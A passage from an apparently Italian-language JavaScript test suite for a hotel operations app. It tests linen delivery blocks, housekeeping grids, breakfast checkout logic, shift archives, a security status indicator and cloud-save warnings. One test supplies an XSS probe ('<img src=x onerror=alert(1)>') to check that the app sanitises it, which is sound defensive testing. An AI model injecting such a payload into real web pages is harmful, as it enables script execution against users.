    scena(tutti.filter(function (d) { return d !== '10/11/2026'; }), [g07, g10, g12]);
    bl = _biaDistBlocchi('sa', '14/11/2026');
    ok('consumi mancanti anche fuori dal periodo: bloccata', bl.length && bl[0].titolo + ' ' + bl[0].date.join(), 'Mancano dei consumi 10/11/2026');

    // consumi di oggi non ancora inseriti (la vigilia, prima del pomeriggio)
    scena(tutti.slice(0, -1), [g07, g10, g12]);
    bl = _biaDistBlocchi('sa', '14/11/2026');
    ok('consumi di oggi mancanti: bloccata', bl.length && bl[0].date.join(), '13/11/2026');

    // numero fuori dal normale in attesa di riscrittura sul 13
    scena(tutti, [g07, g10, g12]);
    _biaRiscrivi = { k: 'sa|13/11/2026', voci: { Federa: 1 }, msg: ['x'] };
    bl = _biaDistBlocchi('sa', '14/11/2026');
    ok('numero da riscrivere: bloccata', bl.map(function (b) { return b.titolo; }).join(), 'Consumi da riscrivere');
    _biaRiscrivi = { k: 'bh|13/11/2026', voci: { Federa: 1 }, msg: ['x'] };
    ok('numero da riscrivere dell\'ALTRA struttura: non blocca', _biaDistBlocchi('sa', '14/11/2026').length, 0);

    // la ristampa di una consegna registrata non si blocca (usa il totale congelato)
    scena(tutti, [g07, g10, g12, { id: 'g14', hotel: 'sa', data: '14/11/2026', consegnato: { Federa: 10 }, ricevuto: {} }]);
    ok('consegna gia\' registrata: nessun blocco', _biaDistBlocchi('sa', '14/11/2026').length, 0);

    // il riquadro: pulsante spento con un blocco, acceso quando tutto e' in regola
    scena(tutti, [g07, g10]);
    var hb = _biaPannelloDistinta(_biaOggi());
    ok('riquadro: pulsante spento se non in regola', /id="bia-stampa" onclick="biaPrintDistinta\(\)" disabled/.test(hb), true);
    ok('riquadro: dice cosa manca', /Consegne non registrate/.test(hb) && /biaVaiA\('sa','consegna','12\/11\/2026'\)/.test(hb), true);
    // 22/11/2026, il QM: "specificare i mesi, non solo i giorni"
    ok('riquadro: la data dice anche il mese', />giovedì 12 novembre(?: 2026)?<\/a>/.test(hb), true);
    ok('il testo dell\'avviso dice anche il mese', /giovedì 12 novembre/.test(_biaDistBlocchi('sa', '14/11/2026')[0].testo), true);
    ok('anno diverso: si scrive anche l\'anno', _biaGgMese(new Date(new Date().getFullYear() - 1, 11, 30)).slice(-4), String(new Date().getFullYear() - 1));
    ok('anno corrente: niente anno', /\d{4}$/.test(_biaGgMese(new Date(new Date().getFullYear(), 0, 5))), false);
    scena(tutti, [g07, g10, g12]);
    hb = _biaPannelloDistinta(_biaOggi());
    ok('riquadro: pulsante acceso se in regola', /id="bia-stampa" onclick="biaPrintDistinta\(\)"\s+style/.test(hb), true);
    ok('riquadro: dice i pezzi che escono', /Tutto in regola:<\/strong> escono <strong>10<\/strong>/.test(hb), true);
    // un giorno futuro del periodo non e' un collegamento
    _biaOggi = function () { return new Date(2026, 10, 12); };
    scena(tutti.slice(0, 6), [g07, g10, g12]);
    hb = _biaPannelloDistinta(_biaOggi());
    ok('riquadro: un giorno non ancora arrivato non si apre', /venerdì 13 novembre(?: 2026)? \(non ancora arrivato\)/.test(hb), true);
    _biaOggi = function () { return new Date(2026, 10, 13); };

    // la pagina: la distinta ha il suo riquadro, PRIMA della consegna, e la consegna non stampa piu'
    scena(tutti, [g07, g10, g12]);
    var box = { innerHTML: '' };
    campi['bia-content'] = box;
    biaRender();
    var H = box.innerHTML, iD = H.indexOf('id="bia-dist-panel"'), iC = H.indexOf('Consegna biancheria pulita');
    ok('pagina: c\'e\' il riquadro della distinta', iD > 0, true);
    ok('pagina: la distinta viene prima della consegna', iD > 0 && iC > iD, true);
    ok('pagina: un solo pulsante di stampa', (H.match(/onclick="biaPrintDistinta\(\)"/g) || []).length, 1);
    ok('pagina: nel riquadro della consegna nessuna stampa', /biaPrintDistinta\(\)/.test(H.slice(iC, H.indexOf('id="bia-registra"'))), false);
  } finally {
    document.getElementById = veroEl; cqAvviso = veroAv; _biaOggi = veroOggi; window.open = veroOpen;
    _bia = prima; _biaHotel = ph; _biaRiscrivi = pr; _biaDist = pd;
  }
})();

sez('Operativa HKP: si apre con la colonna di oggi al centro');
// 22/11/2026, il QM: "aprire il modulo con la colonna della data odierna piu' centrata".
(function () {
  var veroEl = document.getElementById, veroQs = document.querySelector;
  var th = { getBoundingClientRect: function () { return { left: 1500, width: 40 }; } };
  var box = { scrollLeft: 0, querySelector: function (q) { return q === '[data-hkpoggi]' ? th : null; } };
  var corpo = { querySelector: function (q) { return q === '[data-hkpnr]' ? box : null; } };
  var area = { getBoundingClientRect: function () { return { left: 270, width: 1170 }; } };
  document.getElementById = function (id) { return id === 'hkpN-sa-body' ? corpo : null; };
  document.querySelector = function (q) { return q === '.content' ? area : null; };
  try {
    _hkpNCentraOggi('sa');
    ok('la colonna di oggi va al centro della pagina', box.scrollLeft, 1500 + 20 - (270 + 585));
    box.scrollLeft = 0; th = null;
    _hkpNCentraOggi('sa');
    ok('mese senza oggi: resta dal giorno 1', box.scrollLeft, 0);
    th = { getBoundingClientRect: function () { return { left: 0, width: 0 }; } };
    _hkpNCentraOggi('sa');
    ok('vista nascosta: non si sposta', box.scrollLeft, 0);
  } finally { document.getElementById = veroEl; document.querySelector = veroQs; }
  var src = String(hkpNRenderGrid);
  ok('la colonna di oggi e\' marcata', /data-hkpoggi/.test(src), true);
  ok('ridisegnando la stessa griglia si resta dove si era', /vecchio\.scrollLeft/.test(src) && /nuovo\.scrollLeft=restaA/.test(src), true);
  ok('aprendo il modulo si ricentra', /_hkpNCentra\.sa=true/.test(String(setView)), true);
})();

sez('Colazione: chi e\' in check out anche prima del caricamento del mattino');
// 23/11/2026, il QM: "questa mattina prima dell'upload le camere in check out erano ancora
// quelle di ieri". Snapshot caricato domenica 22/11, oggi lunedi' 23/11.
(function () {
  var veroD = BKF_ROOM_INFO_DATE;
  var lun = new Date(2026, 10, 23), mar = new Date(2026, 10, 24), dom = new Date(2026, 10, 22);
  var partitoIeri = { camera: 'Art 1', tipo: 'partenza', checkin: '20/11/2026', checkout: '22/11/2026' };
  var parteOggi   = { camera: 'Art 2', tipo: 'fermata',  checkin: '20/11/2026', checkout: '23/11/2026' };
  var unaNotte    = { camera: '204',   tipo: 'arrivo',   checkin: '22/11/2026', checkout: '23/11/2026' };
  var resta       = { camera: '205',   tipo: 'fermata',  checkin: '21/11/2026', checkout: '25/11/2026' };
  var tutti = [partitoIeri, parteOggi, unaNotte, resta];
  function cam(l) { return l.map(function (r) { return r.camera; }).join(); }
  try {
    BKF_ROOM_INFO_DATE = '22/11/2026';
    ok('snapshot di ieri: non vale per oggi', _bkfSnapDelGiorno(lun), false);
    ok('snapshot di ieri: vale per ieri', _bkfSnapDelGiorno(dom), true);
    var snap = _bkfSnapDelGiorno(lun);
    ok('check out di oggi: non i partiti di ieri', cam(tutti.filter(function (r) { return _bkfInCheckout(r, lun, snap); })), 'Art 2,204');
    ok('in casa stamattina: chi e\' arrivato ieri si', cam(tutti.filter(function (r) { return _bkfGuestPresentOn(r, lun); })), 'Art 2,204,205');
    ok('check out di domani', cam(tutti.filter(function (r) { return _bkfInCheckout(r, mar, false); })), '');
    // stesso giorno del caricamento: decide il tipo, come prima
    ok('snapshot di oggi: decide il tipo', cam(tutti.filter(function (r) { return _bkfInCheckout(r, dom, true); })), 'Art 1');
    ok('snapshot di oggi: chi arriva oggi non e\' ancora in casa', _bkfPresenteIl(unaNotte, dom, true), false);
    BKF_ROOM_INFO_DATE = '';
    ok('senza data dello snapshot: si ragiona sulle date', _bkfSnapDelGiorno(lun), false);
  } finally { BKF_ROOM_INFO_DATE = veroD; }
})();

sez('Operativa HKP: una sigla scritta prima di cambiare mese si salva lo stesso');
// 23/11/2026: la freccia del mese annullava il salvataggio in attesa (2 secondi dopo l'ultima
// casella), e la sigla non arrivava mai sul cloud ne' in questo browser. I controlli girano
// senza attese: si guarda quello che succede subito (copia locale e coda del salvataggio).
(function () {
  var veroR = hkpNRender, veroMon = HKP_NMON.sa, veroDirty = _hkpNdirty, veroData = _hkpNdata, veroCoda = _hkpNcoda, veroS = _hkpNScrivi;
  var chiamate = [];
  hkpNRender = function () {};
  _hkpNScrivi = function (p, sk, ck) { chiamate.push(sk + '|' + ck); return Promise.resolve(true); };
  try {
    HKP_NMON.sa = '2026-11'; _hkpNdirty = {}; _hkpNdata = {}; _hkpNcoda = {};
    try { localStorage.removeItem('qm_hkpN_sa_2026-11'); } catch (e) {}
    hkpNSetCell('sa', 'camere', 0, '22', 'rp');
    hkpNNavMon('sa', -1);
    var loc = {}; try { loc = JSON.parse(localStorage.getItem('qm_hkpN_sa_2026-11') || '{}'); } catch (e) {}
    ok('cambiando mese la sigla resta in questo browser', loc['camere:0_22'], 'RP');
    ok('e parte il salvataggio del mese in cui e\' stata scritta', !!_hkpNcoda['sa_2026-11'], true);
    ok('il mese mostrato e\' cambiato', HKP_NMON.sa, '2026-10');
    // un mese non mostrato si salva col suo nome (nuovo tentativo dopo un errore)
    _hkpNcoda = {};
    hkpNSave('sa', '2026-11');
    ok('salvataggio di un mese non mostrato', Object.keys(_hkpNcoda).join(), 'sa_2026-11');
    ok('il nuovo tentativo passa il suo mese', /hkpNSave\(p,ck\.slice\(p\.length\+1\)\)/.test(String(_hkpNScrivi === veroS ? veroS : veroS)), true);
  } finally {
    hkpNRender = veroR; HKP_NMON.sa = veroMon; _hkpNdirty = veroDirty; _hkpNdata = veroData; _hkpNcoda = veroCoda; _hkpNScrivi = veroS;
  }
})();

sez('Pannello App: la Registration Galleria con interruttore e ultimo utilizzo');
// 23/11/2026, il QM: «inseriscimela nel pannello app, attivarla e disattivarla da remoto».
(function () {
  var t = function (h) { return String(h).replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ').trim(); };
  ok('link spento: lo dice', t(_miniappRcStato(false, null, true)), 'Solo da Compass OPS link spento · nessun utilizzo registrato');
  ok('link spento: non conta come app spenta', MS_APPS.filter(function (a) { return a.k === 'rc'; })[0].on(), true);
  // 01/01/2027, il QM: l'interruttore spegne il link, mai le schede dentro Compass OPS.
  var pag = leggi('registration-galleria.html');
  var spento = eval('(' + (pag.match(/function _rcLinkSpento\([\s\S]*?\n\}/) || ['function(){}'])[0] + ')');
  ok('link spento: chi apre dal link si ferma', spento('{"attiva":false}', false), true);
  ok('link spento: dentro Compass OPS si lavora', spento('{"attiva":false}', true), false);
  ok('link acceso o mai toccato: aperto', [spento('{"attiva":true}', false), spento(null, false), spento('rotto', false)].join(), 'false,false,false');
  ok('la pagina usa davvero quella regola', /spenta=_rcLinkSpento\(j&&j\.value,_rcDentroOps\(\)\)/.test(pag), true);
  // 01/01/2027, il QM: il logo di Compass OPS dice OPS, ovunque compaia.
  ok('logo di Compass OPS: mai «QM»', (leggi('compass-ops.html').match(/Compass <span[^>]*>(QM|OPS)</g) || []).map(function (x) { return x.slice(-4, -1); }).join(), 'OPS,OPS,OPS,OPS,OPS');
  ok('?dentro=1 scritto a mano non basta', /function _rcDentroOps\(\)\{[^\n]*window\.top!==window\.self/.test(pag), true);
  ok('accesa, mai usata', t(_miniappRcStato(true, null, true)), 'Attiva nessun utilizzo registrato');
  var ts = new Date(); ts.setHours(10, 5, 0, 0);
  ok('ultima stampa', t(_miniappRcStato(true, { ts: ts.getTime(), cosa: 'stampa', n: 3 }, true)), 'Attiva ultimo utilizzo oggi alle 10:05 · stampa di 3 schede');
  ok('ultimo PDF letto', t(_miniappRcStato(true, { ts: ts.getTime(), cosa: 'caricamento', n: 1 }, true)), 'Attiva ultimo utilizzo oggi alle 10:05 · PDF letto, 1 ospite');
  // bg_rc_ultimo lo scrivono i PC della Galleria: niente testo loro arriva nella pagina
  var h = _miniappRcStato(true, { ts: ts.getTime(), cosa: '<img src=x onerror=alert(1)>', n: '<b>9</b>' }, true);
  ok('un testo estraneo nell\'ultimo utilizzo non entra', /<img|onerror|<b>/.test(h), false);
  ok('cloud irraggiungibile: lo dice', t(_miniappRcStato(true, null, false)), 'Dati non raggiungibili');
  ok('il Pannello la carica', /miniappLoadRc\(\)/.test(String(miniappRender)), true);
  ok('l\'interruttore scrive la chiave della Galleria', /kvSetMano\('bg_rc_status'/.test(String(miniappToggleRc)), true);
})();

sez('Sicurezza: il pallino del menu');
// 23/11/2026, il QM: «pallino colorato al menu Sicurezza per controllare che tutto sia ok».
(function () {
  var ora = new Date(2026, 10, 23, 10, 0).getTime(), G = 86400000, H = 3600000;
  function c(x) {
    var b = { abilitato: true, scadePass: ora + 120 * G, ora: ora, portaChiusa: true, backupTs: ora - 7 * H, pin: { qm: true, resident: true, bloccatoFino: 0 } };
    for (var k in x) b[k] = x[k];
    return _qmControlliSicurezza(b);
  }
  ok('tutto a posto: verde', c({}).col, 'green');
  ok('computer non abilitato: rosso', c({ abilitato: false }).col, 'red');
  ok('porta aperta: rosso', c({ portaChiusa: false }).col, 'red');
  ok('Worker che non risponde: arancio', c({ portaChiusa: null }).col, 'amber');
  ok('codice che scade fra 10 giorni: arancio', c({ scadePass: ora + 10 * G }).voci[0].testo, 'Il codice di questo computer scade fra 10 giorni');
  ok('codice scaduto: rosso', c({ scadePass: ora - G }).col, 'red');
  ok('backup di stanotte mancante: arancio', c({ backupTs: ora - 35 * H }).col, 'amber');
  ok('backup fermo da 3 giorni: rosso', c({ backupTs: ora - 3 * G }).voci[0].testo, 'Backup notturno fermo da 3 giorni');
  ok('nessun backup mai: rosso', c({ backupTs: 0 }).col, 'red');
  ok('backup non letto: non giudica', c({ backupTs: undefined }).col, 'green');
  ok('PIN del QM non scelto: arancio', c({ pin: { qm: false, resident: true, bloccatoFino: 0 } }).col, 'amber');
  ok('PIN fermi per tentativi sbagliati: arancio', c({ pin: { qm: true, resident: true, bloccatoFino: ora + 5 * 60000 } }).col, 'amber');
  ok('rosso vince su arancio', c({ portaChiusa: false, backupTs: ora - 35 * H }).col, 'red');
  ok('scadenza letta dal codice', _qmScadePass('1790000000000.abcDEF'), 1790000000000);
  ok('codice senza scadenza leggibile', _qmScadePass('bg.123.x'), 0);
  ok('il verdetto verde lo dice', /tutto in ordine/.test(_qmSicVerdettoHtml(c({}))), true);
  ok('il verdetto rosso elenca cosa', /ACCESSO AL CLOUD APERTO/.test(_qmSicVerdettoHtml(c({ portaChiusa: false }))), true);
  ok('la vista Sicurezza aggiorna il pallino', /qmAggiornaPallinoSicurezza\(\)/.test(String(qmRenderDispositivi)), true);
  ok('Sicurezza: il verdetto diventa il titolo grande', [_qmSicTitolo(c({})), /qmSicTitolo/.test(String(qmAggiornaPallinoSicurezza))].join(), 'Tutto in ordine,true');
  ok('Stato del sistema: il verdetto diventa il titolo grande', /sisTitolo/.test(String(qmRenderStatoSistema)), true);
  {
    // Controlli in più (26/11/2026): copia notturna, ultima modifica dei dati, caricamenti, postazioni.
    const N = new Date(2026, 10, 26, 12).getTime(), D = 86400000;
    const b = { ts: N - 9 * 3600e3, chiavi: 10, chiaviPrima: 11, sparite: ['qm_vecchia'], misure: {
      qm_inv_moves_sa: { n: 120, np: 412, da: '2026-11-25' }, qm_inv_orders: { n: 14, np: 15, da: '2026-11-17' },
      qm_biancheria: { n: 2, np: 6, da: '2026-11-25' }, qm_ddt: { n: 9, np: 9, da: '2026-11-01' } } };
    const c = _sisCopia(b);
    ok('copia: un elenco accorciato di colpo si segnala', c.righe.some(x => /qm_inv_moves_sa.*412 → 120/.test(x.t)), true);
    ok('copia: un calo piccolo no (15 → 14)', c.righe.some(x => /qm_inv_orders/.test(x.t)), false);
    ok('copia: pochi elementi in meno non bastano (6 → 2, meno di 5)', c.righe.some(x => /qm_biancheria/.test(x.t)), false);
    ok('copia: un dato sparito si segnala', c.righe.some(x => /qm_vecchia.*sparito/.test(x.t)), true);
    ok('copia senza misure: si aspetta lo script aggiornato', _sisCopia({ ts: N, chiavi: 5 }).col, 'amber');
    const m = _sisModifiche(b, { 'iMac hotel': { ts: N - 3600e3, dato: 'qm_inv_orders' } }, N);
    const riga = n => m.find(x => x.nome === n);
    ok('modifiche: dal registro, con postazione', riga('Ordini').chi, 'iMac hotel');
    ok('modifiche: dalla copia, in giorni', riga('Inventario detersivi').quando, 'ieri');
    ok('modifiche: fermo oltre la soglia = arancio', riga('Spese fornitori').col, 'amber');
    const car = _sisCaricamenti({ turno: N - 2 * D, pren: N - 3600e3, piano: 0, bsheet: { sa: N - 60e3 } }, N);
    ok('caricamenti: turno della settimana va bene anche se non di oggi', car[0].col, 'green');
    ok('caricamenti: piano mai caricato = rosso', car[2].col, 'red');
    const d = _sicDispositivi({ 'MacBook casa': { ts: N }, 'iPhone QM': { ts: N - D } }, 'MacBook casa', N + 10 * D, N, ['MacBook casa']);
    ok('postazioni: quella mai vista è «nuova»', d.righe.find(x => x.nome === 'iPhone QM').nuovo, true);
    ok('postazioni: permesso in scadenza entro 30 giorni = arancio', d.scad.col, 'amber');
  }
})();

sez('Preferenze Turnazione: la settimana prossima intera anche a cavallo del mese');
// 23/11/2026: settimana 30/11 – 06/12. Novembre mostrava solo il 30, il riquadro oro copriva
// una colonna e la sua linguetta allargava tutto il calendario (finiva sotto la tabella).
(function () {
  var sett = ['30/11/2026', '01/12/2026', '02/12/2026', '03/12/2026', '04/12/2026', '05/12/2026', '06/12/2026'];
  var nov = _tpCelleMese(2026, 10, sett), dic = _tpCelleMese(2026, 11, sett);
  var riga = function (cc) { var x = cc.filter(function (c) { return sett.indexOf(c.key) >= 0; }); return x.map(function (c) { return c.r + ':' + c.c; }).join(' '); };
  ok('novembre: tutti e 7 i giorni della settimana', nov.filter(function (c) { return sett.indexOf(c.key) >= 0; }).length, 7);
  ok('novembre: una riga sola, da lunedi\' a domenica', riga(nov), '7:1 7:2 7:3 7:4 7:5 7:6 7:7');
  ok('novembre: i giorni di dicembre sono segnati come fuori', nov.filter(function (c) { return c.fuori; }).map(function (c) { return c.d + ' ' + c.mese; }).join(','), '1 dic,2 dic,3 dic,4 dic,5 dic,6 dic');
  ok('dicembre: c\'e\' anche il 30 novembre, nella prima riga', dic.filter(function (c) { return c.fuori; }).map(function (c) { return c.key + '@' + c.r + ':' + c.c; }).join(), '30/11/2026@2:1');
  ok('dicembre: la settimana nella prima riga', riga(dic), '2:1 2:2 2:3 2:4 2:5 2:6 2:7');
  ok('un mese che non tocca la settimana resta com\'e\'', _tpCelleMese(2026, 9, sett).length, 31);
  ok('settimana tutta dentro il mese: niente giorni in piu\'', _tpCelleMese(2026, 10, ['16/11/2026', '17/11/2026', '18/11/2026', '19/11/2026', '20/11/2026', '21/11/2026', '22/11/2026']).length, 30);
  var src = String(turniPrefRender);
  ok('le colonne non si allargano (minmax)', /class="tp-cal-griglia/.test(src) && !/repeat\(7,1fr\)/.test(src), true);
  // settimana nella prima riga: la linguetta non copre le lettere dei giorni (23/11/2026)
  ok('settimana nella prima riga: si fa posto alla linguetta', /if\(r===2\)_tpSettPrima=true;/.test(src) && /tp-sett-prima/.test(src) && /class="tp-cal-int"/.test(src), true);
})();

sez('Preferenze Turnazione: anno scritto «0026» nel modulo (01/12/2026)');
// Una richiesta per il 25/12 era scritta 25/12/0026: il foglio la prende per l'anno 26 e non
// compariva né nel calendario né nella settimana né nel riepilogo.
ok('25/12/0026 si legge 25/12/2026',             _tpFmtDate('25/12/0026'), '25/12/2026');
ok('anche l\'anno 0025 e la forma ISO',          _tpFmtDate('19/09/0025') + ' ' + _tpFmtDate('0026-12-25'), '19/09/2025 25/12/2026');
ok('le date giuste restano come sono',            _tpFmtDate('02/01/2027') + ' ' + _tpFmtDate('2026-12-25T10:00:00Z') + ' ' + _tpFmtDate(''), '02/01/2027 25/12/2026 —');
ok('la richiesta 0026 conta nella settimana del 21/12',
   _tpConsuntivo([{ nome: 'Rossi Prova', reparto: 'Breakfast', preferenza: 'RIPOSO', giornoRichiesto: '25/12/0026' }], 'tutti', new Date(2026, 11, 16, 12)).righe.map(function (x) { return x.nome + ' ' + x.sett; }).join(), 'Rossi Prova 1');

sez('Colazioni: un caricamento stretto non cancella la previsione');
// Il grafico della previsione e' lo strumento su cui la responsabile organizza il
// servizio. Un export del PMS filtrato su un giorno solo sostituiva l'intera serie e lo
// azzerava, senza alcun segnale (22/08/2026, ore 21:18).
function _gio(off, v) {
  var d = new Date(); d.setHours(0, 0, 0, 0); d.setDate(d.getDate() + off);
  return { data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
           label: 'x', adulti: v, bambini: 0, noCol: 0 };
}
var serie = [_gio(0, 55), _gio(1, 39), _gio(2, 31), _gio(3, 49)];
var stretto = _bkfFondi(serie, [_gio(0, 60)]);
ok('caricamento di un giorno solo: la serie resta', stretto.length, 4);
ok('il giorno caricato e\' aggiornato',             stretto[0].adulti, 60);
ok('i giorni futuri restano quelli di prima',       stretto[3].adulti, 49);
var esteso = _bkfFondi(serie, [_gio(3, 50), _gio(4, 44)]);
ok('un caricamento piu\' ampio aggiunge i giorni',  esteso.length, 5);
ok('e sovrascrive quelli in comune',                esteso[3].adulti, 50);
ok('la serie resta in ordine di data',
   esteso.map(function (d) { return d.data; }).join('|') ===
   esteso.map(function (d) { return d.data; }).slice().sort(function (a, b) {
     return a.slice(6) + a.slice(3, 5) + a.slice(0, 2) < b.slice(6) + b.slice(3, 5) + b.slice(0, 2) ? -1 : 1; }).join('|'), true);
ok('i giorni molto vecchi non si accumulano',       _bkfFondi([_gio(-30, 10)], [_gio(0, 55)]).length, 1);
ok('senza dati precedenti funziona lo stesso',      _bkfFondi(null, [_gio(0, 55)]).length, 1);

sez('Archivio delle settimane di turno');
// Finora caricare il turno nuovo cancellava quello vecchio: nessuna settimana passata
// restava, e senza settimane passate non esistono statistiche.
// Le date sono RELATIVE a oggi, non scritte a mano: turniVoceStorico corregge gli anni
// sbagliati (vedi piu' sotto), e una settimana fissa nel 2026 fra un anno verrebbe spostata
// dal correttore, facendo fallire questi controlli con un messaggio incomprensibile.
function _giornoRelativo(scarto) {
  var d = new Date(); d.setHours(10, 0, 0, 0); d.setDate(d.getDate() + scarto);
  return d;
}
function _iso(d) {
  return d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0');
}
var _g0 = _giornoRelativo(-7), _g1 = _giornoRelativo(-6), _g6 = _giornoRelativo(-1);
var _sett = { giorni: [
  { date: _g0.toISOString(), label: 'primo', shifts: { 'Rossi M.': 'P', 'Bianchi A.': 'R' } },
  { date: _g1.toISOString(), label: 'secondo', shifts: { 'Rossi M.': 'CG' } },
  { date: _g6.toISOString(), label: 'ultimo', shifts: { 'Rossi M.': 'R' } }
] };
var _voce = turniVoceStorico(_sett);
ok('la settimana si archivia sotto il primo giorno', _voce.chiave, _iso(_g0));
ok('conserva il primo e l\'ultimo giorno', _voce.dal + '→' + _voce.al, _iso(_g0) + '→' + _iso(_g6));
ok('conserva tutti i giorni',              _voce.giorni.length, 3);
ok('e i turni di ciascuno',                _voce.giorni[0].shifts['Rossi M.'], 'P');
ok('anche i riposi, che servono a contarli', _voce.giorni[0].shifts['Bianchi A.'], 'R');
ok('porta il momento in cui e\' stata archiviata', typeof _voce.ts === 'number' && _voce.ts > 0, true);
// Un turno vuoto o malformato non deve sporcare l'archivio con voci senza data.
ok('settimana vuota: niente da archiviare',  turniVoceStorico({ giorni: [] }), null);
ok('dato assente: niente da archiviare',     turniVoceStorico(null), null);
ok('giorni senza data valida vengono scartati',
   turniVoceStorico({ giorni: [{ date: 'boh', shifts: {} }] }), null);
// Anno sbagliato nella foto del planning: il 24/08/2026 la settimana 17-23 agosto e' finita
// in archivio due volte, una col 2025 e una col 2026, e le statistiche la contavano DUE
// VOLTE — la prima con i dati vecchi. Si carica sempre la settimana in corso: se le date
// cadono a un anno di distanza, l'anno e' sbagliato e va riportato a oggi.
// Il planning comincia di lunedi' (01/12/2026: con «oggi meno 7» il 24/11/2026, un anno indietro
// era il 24/11/2025, proprio un lunedi', e _annoSettimana lo lasciava stare: il controllo falliva
// solo in certi giorni). Con un vero lunedi' l'anno sbagliato non cade mai di lunedi'.
var _lunS = _giornoRelativo(-7); _lunS.setDate(_lunS.getDate() - ((_lunS.getDay() + 6) % 7));
var _domS = new Date(_lunS.getTime()); _domS.setDate(_domS.getDate() + 6);
var _settLun = { giorni: [
  { date: _lunS.toISOString(), shifts: { 'Rossi M.': 'P' } },
  { date: _domS.toISOString(), shifts: { 'Rossi M.': 'R' } }
] };
var _annoStorto = { giorni: [
  { date: new Date(_lunS.getFullYear() - 1, _lunS.getMonth(), _lunS.getDate(), 10).toISOString(), shifts: { 'Rossi M.': 'P' } },
  { date: new Date(_domS.getFullYear() - 1, _domS.getMonth(), _domS.getDate(), 10).toISOString(), shifts: { 'Rossi M.': 'R' } }
] };
ok('un anno indietro viene riportato a oggi', turniVoceStorico(_annoStorto).chiave, _iso(_lunS));
ok('e finisce nella stessa voce del turno giusto',
   turniVoceStorico(_annoStorto).chiave, turniVoceStorico(_settLun).chiave);
// I turni NON si toccano: si corregge la data, non quello che ha fatto la gente.
ok('i turni restano quelli scritti', turniVoceStorico(_annoStorto).giorni[0].shifts['Rossi M.'], 'P');
// Una settimana lontana ma non di un anno resta dov'e': spostarla sarebbe inventare.
var _lontana = { giorni: [{ date: new Date(_g0.getFullYear(), _g0.getMonth() - 6, 12, 10).toISOString(), shifts: {} }] };
ok('sei mesi fa non e\' un anno sbagliato: non si tocca',
   turniVoceStorico(_lontana).chiave.slice(0, 4), _lontana.giorni[0].date.slice(0, 4));
// L'archivio GIA' SCRITTO va ripulito in lettura: la correzione dell'anno vale da qui in
// avanti, ma la settimana doppia era gia' dentro e falsava ogni conteggio.
var _sporco = {};
_sporco[_iso(_g0)] = { chiave: _iso(_g0), dal: _iso(_g0), al: _iso(_g6), ts: 2000,
  giorni: [{ data: _iso(_g0), shifts: { 'Rossi M.': 'AC' } }] };
_sporco['2000-01-03'] = { chiave: '2000-01-03', dal: '2000-01-03', al: '2000-01-09', ts: 1000,
  giorni: [{ data: _iso(new Date(_g0.getFullYear() - 1, _g0.getMonth(), _g0.getDate())), shifts: { 'Rossi M.': 'CC' } }] };
var _pulito = turniRipuliArchivio(_sporco);
ok('la settimana doppia diventa una',   Object.keys(_pulito).length, 1);
ok('e resta sotto la data giusta',      Object.keys(_pulito)[0], _iso(_g0));
ok('vince la versione archiviata dopo', _pulito[_iso(_g0)].giorni[0].shifts['Rossi M.'], 'AC');
ok('una voce senza giorni viene scartata', Object.keys(turniRipuliArchivio({ x: { giorni: [] } })).length, 0);

// ── I conteggi derivati dal Piano non si riscrivono da soli ────────────────
// Portavano `caricato: new Date()`, quindi ogni derivazione produceva un contenuto diverso
// e kvSet non poteva riconoscerla come ripetizione: due scritture sul cloud a ogni giro di
// aggiornamento, con nessuno che toccava niente. Il tetto giornaliero e' 1.000 ed era gia'
// finito una volta (03/09/2026).
(function () {
  var _ls = localStorage.getItem('qm_hk_soul');
  var scritte = 0;
  var _kv = kvSetSeDiverso;
  kvSetSeDiverso = function (k, v) { if (k === 'qm_hk_soul') scritte++; return _kv(k, v); };
  localStorage.removeItem('qm_hk_soul');
  var dato = { struttura: 'SoulArt Hotel', giorni: [{ label: 'Lun 1/9', partenze: 3 }], caricato: '2026-09-04T08:00:00.000Z', _ts: 1 };
  _hkSalvaDerivato('qm_hk_soul', dato);
  ok('la prima volta si scrive', scritte, 1);
  // Stessi numeri, segnatempo diverso: e' lo stesso dato riletto, non un dato nuovo.
  _hkSalvaDerivato('qm_hk_soul', { struttura: 'SoulArt Hotel', giorni: [{ label: 'Lun 1/9', partenze: 3 }], caricato: '2026-09-04T09:30:00.000Z', _ts: 2 });
  ok('lo stesso conteggio non si riscrive', scritte, 1);
  ok('e resta il segnatempo originale',
     JSON.parse(localStorage.getItem('qm_hk_soul')).caricato, '2026-09-04T08:00:00.000Z');
  // Numeri diversi: quello si', va salvato.
  _hkSalvaDerivato('qm_hk_soul', { struttura: 'SoulArt Hotel', giorni: [{ label: 'Lun 1/9', partenze: 4 }], caricato: '2026-09-04T10:00:00.000Z', _ts: 3 });
  ok('un conteggio cambiato si scrive', scritte, 2);

// ── Una scrittura non riuscita non deve restare muta ───────────────────────
// kvSet torna false, ma quasi tutti i punti che la chiamano scartano il risultato: il dato
// resta sul dispositivo e nessuno lo dice. E' successo il 03/09/2026 col tetto giornaliero
// esaurito — Compass sembrava salvare e le altre postazioni non vedevano niente.
// Si prova la parte sincrona (il conto e l'avviso): la banca di controlli non aspetta le
// promesse, e un controllo asincrono qui non verrebbe eseguito affatto.
(function () {
  _kvFallite = {};
  var vecchio = document.getElementById('qmAvvisoScritture');
  if (vecchio && vecchio.remove) vecchio.remove();

  _kvNonRiuscita('qm_prova');
  ok('la scrittura non riuscita viene contata', Object.keys(_kvFallite).length, 1);
  ok('e lo dice a schermo',        !!document.getElementById('qmAvvisoScritture'), true);
  ok('e dice dove sono rimasti i dati', /resta solo su questo computer/.test(_kvTestoAvviso(1)), true);
  ok('al singolare è scritto al singolare', /Un dato non è arrivato/.test(_kvTestoAvviso(1)), true);

  _kvNonRiuscita('qm_prova2');
  ok('due chiavi diverse, un avviso solo che le somma', /2 dati non sono arrivati/.test(_kvTestoAvviso(Object.keys(_kvFallite).length)), true);

  _kvRiuscita('qm_prova');
  _kvRiuscita('qm_prova2');
  ok('quando le scritture riescono il conto si azzera', Object.keys(_kvFallite).length, 0);
})();

// ── ...e nemmeno deve restare accesa per sempre ────────────────────────────
// Il registro del giorno era un numero solo che non tornava mai indietro: un intoppo alle 7
// del mattino faceva dire "3 dati non sono arrivati sul cloud" fino a mezzanotte, anche dopo
// che quei dati erano arrivati. Ricaricare i PDF non spegneva niente, perche' NIENTE lo
// poteva spegnere (09/09/2026, visto su iPad). E non diceva quali dati fossero.
(function () {
